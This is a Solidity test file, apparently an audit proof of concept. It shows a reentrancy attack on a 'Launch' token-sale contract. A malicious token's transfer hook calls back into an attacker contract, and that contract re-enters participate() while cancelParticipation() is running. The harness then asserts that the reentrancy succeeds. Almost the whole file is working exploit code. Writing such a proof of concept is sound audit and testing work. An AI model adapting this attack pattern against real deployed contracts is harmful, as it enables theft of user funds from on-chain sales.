// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

interface ICallback_441_L08_r1 {
    function onTokenTransfer() external;
}

contract MaliciousToken_441_L08_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint8 public decimals = 18;
    uint256 public totalSupply;
    address public callbackTarget;
    bool public armed;

    function setCallbackTarget(address target) external {
        callbackTarget = target;
    }

    function setArmed(bool value) external {
        armed = value;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        if (armed && to == callbackTarget) {
            armed = false;
            ICallback_441_L08_r1(callbackTarget).onTokenTransfer();
        }
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) {
            allowance[from][msg.sender] = allowed - amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Attacker_441_L08_r1 {
    Launch public launch;
    MaliciousToken_441_L08_r1 public token;
    ParticipationRequest internal reentryReq;
    bytes internal reentrySig;
    bool public reentrySuccess;
    bool public reentryAttempted;

    constructor(Launch _launch, MaliciousToken_441_L08_r1 _token) {
        launch = _launch;
        token = _token;
    }

    function setReentry(ParticipationRequest calldata req, bytes calldata sig) external {
        reentryReq = req;
        reentrySig = sig;
    }

    function participateFirst(ParticipationRequest calldata req, bytes calldata sig) external {
        token.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
    }

    function attack(CancelParticipationRequest calldata req, bytes calldata sig) external {
        token.approve(address(launch), type(uint256).max);
        token.setArmed(true);
        launch.cancelParticipation(req, sig);
    }

    function onTokenTransfer() external {
        require(msg.sender == address(token), "only token");
        reentryAttempted = true;
        ParticipationRequest memory req = reentryReq;
        bytes memory sig = reentrySig;
        (bool ok,) = address(launch).call(abi.encodeWithSelector(Launch.participate.selector, req, sig));
        reentrySuccess = ok;
    }
}

contract Exploit_441_L08_r1 is ExhibitHarness {
    function _setupMaliciousGroup(bytes32 groupId, address token) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: type(uint256).max,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: type(uint256).max,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, token, cfg, settings);
        vm.stopPrank();
    }

    function _makeParticipationRequest(
        bytes32 groupId,
        bytes32 participationId,
        bytes32 userId,
        address user,
        uint256 tokenAmount
    ) private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(0),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeCancelRequest(
        bytes32 groupId,
        bytes32 participationId,
        bytes32 userId,
        address user
    ) private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MaliciousToken_441_L08_r1 token = new MaliciousToken_441_L08_r1();
        Attacker_441_L08_r1 attacker = new Attacker_441_L08_r1(launch, token);
        token.setCallbackTarget(address(attacker));
        _attacker(address(attacker));

        bytes32 groupId = keccak256("malicious-group");
        _setupMaliciousGroup(groupId, address(token));
        token.mint(address(attacker), type(uint256).max);

        ParticipationRequest memory req1 = _makeParticipationRequest(
            groupId, keccak256("p1"), keccak256("u1"), address(attacker), 1
        );
        req1.currency = address(token);
        bytes memory sig1 = _signRequest(abi.encode(req1));
        attacker.participateFirst(req1, sig1);

        ParticipationRequest memory req2 = _makeParticipationRequest(
            groupId, keccak256("p2"), keccak256("u2"), address(attacker), type(uint256).max
        );
        req2.currency = address(token);
        bytes memory sig2 = _signRequest(abi.encode(req2));
        attacker.setReentry(req2, sig2);

        CancelParticipationRequest memory cancelReq = _makeCancelRequest(
            groupId, keccak256("p1"), keccak256("u1"), address(attacker)
        );
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));
        attacker.attack(cancelReq, cancelSig);

        assertTrue(attacker.reentrySuccess(), "reentrancy blocked");
    }
}
